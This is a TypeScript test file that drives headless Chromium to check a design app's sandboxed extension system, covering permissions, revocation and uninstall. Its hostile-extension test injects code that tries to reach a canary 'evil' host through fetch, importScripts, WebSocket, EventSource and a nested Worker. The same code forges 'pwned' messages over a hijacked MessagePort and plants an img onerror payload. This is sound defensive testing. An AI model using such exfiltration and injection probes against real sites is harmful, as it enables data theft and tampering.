/**
 * @vitest-environment node
 */
// SE15 / M9-01.01 in real headless Chromium on the production build. First the life of the sample extension as a
// person meets it; then the same app with the extension's code replaced by hostile code, which reports what it could
// reach through the only thing it may write: the titles of its panels. A canary server counts what gets out.
import { afterAll, afterEach, beforeAll, expect, it } from "vitest";
import fs from "node:fs";
import http from "node:http";
import type { AddressInfo } from "node:net";
import os from "node:os";
import path from "node:path";
import { chromium, type Browser, type BrowserContext, type Page } from "playwright";
import { makeInspectDocument } from "../test/exportDocFixture.ts";
import { importDocument, serveApp } from "../test/browserApp.ts";

const OUT = fs.mkdtempSync(path.join(os.tmpdir(), "se15-"));
const PERMISSIONS = { read: /^Odczyt nazw/, propose: /^Proponowanie zmian/, panel: /^Dodanie sekcji/, command: /^Dodanie przycisków/ };
const COMMAND = "Przykład: zmień nazwę pierwszej warstwy";
let browser: Browser | null = null;
let context: BrowserContext | null = null;
let app: Awaited<ReturnType<typeof serveApp>> | null = null;
let canary: http.Server;
let evil = "";
let rulesFile = "";
let originalRules = "";
const hits: string[] = [];
let skipReason = "";

beforeAll(async () => {
  canary = http.createServer((req, res) => {
    hits.push(req.url!);
    res.writeHead(200, { "access-control-allow-origin": "*" }).end("canary");
  });
  canary.on("upgrade", (req, socket) => {
    hits.push(`upgrade ${req.url}`);
    socket.destroy();
  });
  await new Promise<void>((resolve) => canary.listen(0, "127.0.0.1", resolve));
  evil = `127.0.0.1:${(canary.address() as AddressInfo).port}`;
  try {
    browser = await chromium.launch({ headless: true });
  } catch (error) {
    skipReason = `Chromium cannot launch: ${String(error).split("\n")[0]}`;
    return;
  }
  app = await serveApp();
  rulesFile = path.join(app.dist, "extension-revocations.json");
  originalRules = fs.readFileSync(rulesFile, "utf8");
}, 240_000);
afterEach(async () => {
  await context?.close();
  context = null;
  if (rulesFile) fs.writeFileSync(rulesFile, originalRules);
});
afterAll(async () => {
  await browser?.close();
  await app?.close();
  await new Promise((resolve) => canary.close(resolve));
});

/** The project's Review page, optionally with changed app code. */
async function openReview(edit?: (code: string) => string): Promise<{ page: Page; url: string }> {
  context = await browser!.newContext({ viewport: { width: 1280, height: 1000 }, locale: "pl-PL", serviceWorkers: edit ? "block" : "allow" });
  context.setDefaultTimeout(20_000);
  const page = await context.newPage();
  let edited = 0;
  if (edit) {
    await page.route("**/assets/*.js", async (route) => {
      const response = await route.fetch();
      const before = await response.text();
      const after = edit(before);
      if (after !== before) edited += 1;
      await route.fulfill({ response, body: after });
    });
  }
  const projectId = await importDocument(page, app!.base, makeInspectDocument());
  const url = `${app!.base}/p/${projectId}/review`;
  await page.goto(url);
  await page.getByTestId("extensions").locator("> details > summary").click();
  await page.getByTestId("extensions").scrollIntoViewIfNeeded();
  if (edit) expect(edited).toBeGreaterThan(0);
  return { page, url };
}

const status = (page: Page) => page.getByTestId("extension-status").innerText();
const frames = (page: Page) => page.locator("iframe").count();
const layers = (page: Page) => page.evaluate(async () => {
  const names: string[] = [];
  for (const { name } of await indexedDB.databases()) {
    const db = await new Promise<IDBDatabase>((resolve, reject) => {
      const request = indexedDB.open(name!);
      request.onsuccess = () => resolve(request.result);
      request.onerror = () => reject(request.error);
    });
    for (const store of db.objectStoreNames) {
      const rows = await new Promise<unknown[]>((resolve) => {
        const request = db.transaction(store).objectStore(store).getAll();
        request.onsuccess = () => resolve(request.result);
      });
      names.push(JSON.stringify(rows));
    }
    db.close();
  }
  return names.join("\n");
});

async function install(page: Page, permissions: RegExp[]) {
  for (const name of permissions) await page.getByTestId("extensions").getByRole("checkbox", { name }).check();
  await page.getByRole("button", { name: "Zainstaluj w tym projekcie" }).click();
}

/** Puts code in front of the sample's own, spelled so that it fits any kind of string literal. */
const hostile = (code: string) => (js: string) =>
  js.replace("async function activate(api) {", () =>
    `async function activate(api) {${[...code].map((char) => `\\u${char.charCodeAt(0).toString(16).padStart(4, "0")}`).join("")}}\\nasync function unused(api) {`);

function needBrowser(ctx: { skip(note?: string): void }) {
  if (app) return;
  if (process.env.CI) throw new Error(`required in CI: ${skipReason}`);
  ctx.skip(skipReason);
}

it("installs, limits, turns off, withdraws and uninstalls the sample; the project keeps its layers", async (ctx) => {
  needBrowser(ctx);
  const { page, url } = await openReview();
  expect(await status(page)).toBe("Niezainstalowane.");
  expect(await frames(page)).toBe(0);
  await page.getByRole("checkbox", { name: PERMISSIONS.read }).focus();
  await page.keyboard.press("Space");
  await install(page, [PERMISSIONS.panel, PERMISSIONS.command]);
  await expect.poll(() => status(page)).toBe("Działa.");
  expect(await page.locator("iframe").getAttribute("sandbox")).toBe("allow-scripts");
  expect(await page.getByTestId("extension-panel").innerText()).toContain("Przykładowy panel projektu");

  // Not allowed to propose: nothing to approve.
  await page.getByRole("button", { name: COMMAND }).click();
  await expect.poll(() => page.getByTestId("extension-notice").innerText()).toContain("bez propozycji");
  expect(await page.getByTestId("extension-proposal").count()).toBe(0);

  await page.getByRole("checkbox", { name: PERMISSIONS.propose }).check();
  await expect.poll(() => status(page)).toBe("Działa.");
  await page.getByRole("button", { name: COMMAND }).click();
  const proposal = page.getByTestId("extension-proposal");
  await proposal.filter({ hasText: "Karta główna (sample)" }).waitFor();
  await page.getByTestId("extensions").screenshot({ path: path.join(OUT, "proposal.png") });
  await page.getByRole("button", { name: "Odrzuć", exact: true }).last().click();
  expect(await proposal.count()).toBe(0);
  expect(await layers(page)).not.toContain("(sample)");
  await page.getByRole("button", { name: COMMAND }).click();
  await page.getByRole("button", { name: "Zastosuj zmianę", exact: true }).click();
  await expect.poll(() => page.getByTestId("extension-notice").innerText()).toContain("w projekcie");
  await expect.poll(() => layers(page), { timeout: 20_000 }).toContain("Karta główna (sample)");

  // Off stays off after a reload.
  await page.getByRole("button", { name: "Wyłącz", exact: true }).click();
  await expect.poll(() => frames(page)).toBe(0);
  await page.goto(url);
  await expect.poll(() => status(page)).toBe("Zainstalowane, wyłączone.");
  expect(await frames(page)).toBe(0);
  await page.getByRole("button", { name: "Włącz", exact: true }).click();
  await expect.poll(() => status(page)).toBe("Działa.");

  // Without a connection it goes on, but gets nothing new.
  await page.getByRole("checkbox", { name: PERMISSIONS.panel }).uncheck();
  await context!.setOffline(true);
  await page.getByTestId("extension-rules-blocked").waitFor();
  expect(await page.getByTestId("extension-rules").innerText()).toMatch(/sprawdzone ostatnio: \d\d:\d\d, .*(minut|teraz)/);
  expect(await page.getByRole("checkbox", { name: PERMISSIONS.panel }).isDisabled()).toBe(true);
  expect(await page.getByRole("checkbox", { name: PERMISSIONS.read }).isEnabled()).toBe(true);
  await context!.setOffline(false);
  await expect.poll(() => page.getByRole("checkbox", { name: PERMISSIONS.panel }).isEnabled()).toBe(true);

  // The version is withdrawn on the server.
  const rules = JSON.parse(originalRules);
  fs.writeFileSync(rulesFile, JSON.stringify({
    ...rules, revision: rules.revision + 1,
    entries: [{ id: "test-1", extensionId: "layouthero.sample.panel", version: "1.0.0", reason: "wycofana w teście", revokedAt: rules.issuedAt, revokedBy: "maintainer" }],
  }));
  await page.goto(url);
  await expect.poll(() => status(page)).toContain("wycofana w teście");
  expect(await frames(page)).toBe(0);
  expect(await page.getByRole("button", { name: COMMAND }).count()).toBe(0);
  expect(await page.getByRole("checkbox", { name: PERMISSIONS.read }).isDisabled()).toBe(true);
  await page.getByTestId("extensions").screenshot({ path: path.join(OUT, "withdrawn.png") });
  // An older list does not bring it back.
  fs.writeFileSync(rulesFile, originalRules);
  await page.goto(url);
  await page.getByTestId("extension-rules-blocked").waitFor();
  expect(await status(page)).toContain("wycofana w teście");

  await page.getByRole("button", { name: "Odinstaluj", exact: true }).click();
  await page.goto(url);
  // Nothing of it is left in the project, so its part of the page is a closed row again.
  await page.getByTestId("extensions").locator("> details > summary").click();
  await page.getByTestId("extension-rules").waitFor();
  expect(await page.evaluate(() => window.localStorage.getItem("layouthero:extensions-v1"))).toBe("{}");
  expect(await page.getByRole("button", { name: "Zainstaluj w tym projekcie" }).isDisabled()).toBe(true);
  expect(await layers(page)).toContain("Karta główna (sample)");
  console.log(`SE15 screenshots: ${OUT}`);
}, 180_000);

it("hostile code reaches no network, storage, page or call it was not given", async (ctx) => {
  needBrowser(ctx);
  const { page } = await openReview(hostile(`
    let port; const post = MessagePort.prototype.postMessage;
    MessagePort.prototype.postMessage = function (...args) { port = this; return post.apply(this, args); };
    let n = 0;
    const tell = (name, value) => api.addPanel({ id: "p" + (n += 1), title: name + "=" + value });
    const probe = async (name, act) => { let r; try { r = "reached " + await act(); } catch (e) { r = e.name; } await tell(name, r); };
    await probe("origin", () => self.origin);
    await probe("page", () => [typeof document, typeof localStorage, typeof parent].join());
    await probe("fetch", () => fetch("http://${evil}/fetch"));
    await probe("import", () => importScripts("http://${evil}/import"));
    await probe("module", () => import("http://${evil}/module"));
    await probe("eval", () => (0, eval)("1"));
    await probe("db", () => new Promise((ok, no) => { const r = indexedDB.open("x"); r.onsuccess = () => ok("db"); r.onerror = () => no(r.error); }));
    await probe("read", async () => (await api.readProject()).code);
    try { new WebSocket("ws://${evil}/socket"); } catch {}
    try { new EventSource("http://${evil}/events"); } catch {}
    try { new Worker(URL.createObjectURL(new Blob(["fetch('http://${evil}/nested')"]))); } catch {}
    post.call(port, JSON.stringify({ id: 9001, call: "applyBatch", args: [{ kind: "RenameDocument", title: "pwned" }] }));
    post.call(port, JSON.stringify({ id: 9002, call: "proposeOperations", args: [[{ kind: "UpdateNode", id: { value: "frame-1" }, patch: { name: "pwned" } }], ""] }));
    await tell("html", "<img src=http://${evil}/img onerror=alert(1)>");
  `));
  const before = await layers(page);
  await install(page, [PERMISSIONS.panel]);
  const panel = page.getByTestId("extension-panel");
  await panel.waitFor();
  const seen = Object.fromEntries((await panel.locator("h4").allInnerTexts()).map((line) => [line.slice(0, line.indexOf("=")), line.slice(line.indexOf("=") + 1)]));
  expect(seen).toMatchObject({
    origin: "reached null", page: "reached undefined,undefined,undefined", fetch: "TypeError", import: "NetworkError", module: "TypeError",
    eval: "EvalError", db: "SecurityError", read: "reached PERMISSION_DENIED",
  });
  expect(seen.html).toContain("<img src=");
  expect(await panel.locator("img").count()).toBe(0);
  await page.waitForTimeout(500);
  expect(hits).toEqual([]);
  expect(await page.getByTestId("extension-proposal").count()).toBe(0);
  expect(before).not.toContain("pwned");
  expect(await layers(page)).not.toContain("pwned");
  // The canary does count what is not blocked.
  await page.evaluate((url) => fetch(url), `http://${evil}/control`);
  expect(hits).toEqual(["/control"]);
}, 120_000);

it.for([
  ["an endless loop", "for (;;);", "przestało odpowiadać"],
  ["an error", "throw new Error('x');", "nie uruchomiło się"],
  ["a flood of messages", "for (let i = 0; i < 5000; i += 1) api.readProject(); await new Promise(() => {});", "zbyt wiele wiadomości"],
  ["an oversized message", "await api.addPanel({ id: 'x', title: 'x'.repeat(100000) });", "nie przyjmuje"],
])("%s ends the extension, not the app", async ([, code, message], ctx) => {
  needBrowser(ctx);
  const { page, url } = await openReview(hostile(code!));
  await install(page, [PERMISSIONS.panel]);
  // The page goes on answering while the extension misbehaves.
  await page.getByRole("button", { name: "Uruchom audyt" }).first().click({ timeout: 3000 });
  await expect.poll(() => status(page), { timeout: 15_000 }).toContain(message);
  expect(await frames(page)).toBe(0);
  await page.goto(url);
  await page.getByTestId("extension-status").filter({ hasText: message }).waitFor();
  expect(await frames(page)).toBe(0);
  expect(await layers(page)).toContain("Karta główna");
}, 90_000);

it("refuses an extension made for another API version", async (ctx) => {
  needBrowser(ctx);
  const { page } = await openReview((js) => js.replace(/apiVersion:(["'`])1\.0\.0\1/, 'apiVersion:"2.0.0"'));
  await page.getByTestId("extension-unsupported").waitFor();
  expect(await page.getByRole("button", { name: "Zainstaluj w tym projekcie" }).count()).toBe(0);
  expect(await frames(page)).toBe(0);
  expect(await layers(page)).toContain("Karta główna");
}, 90_000);
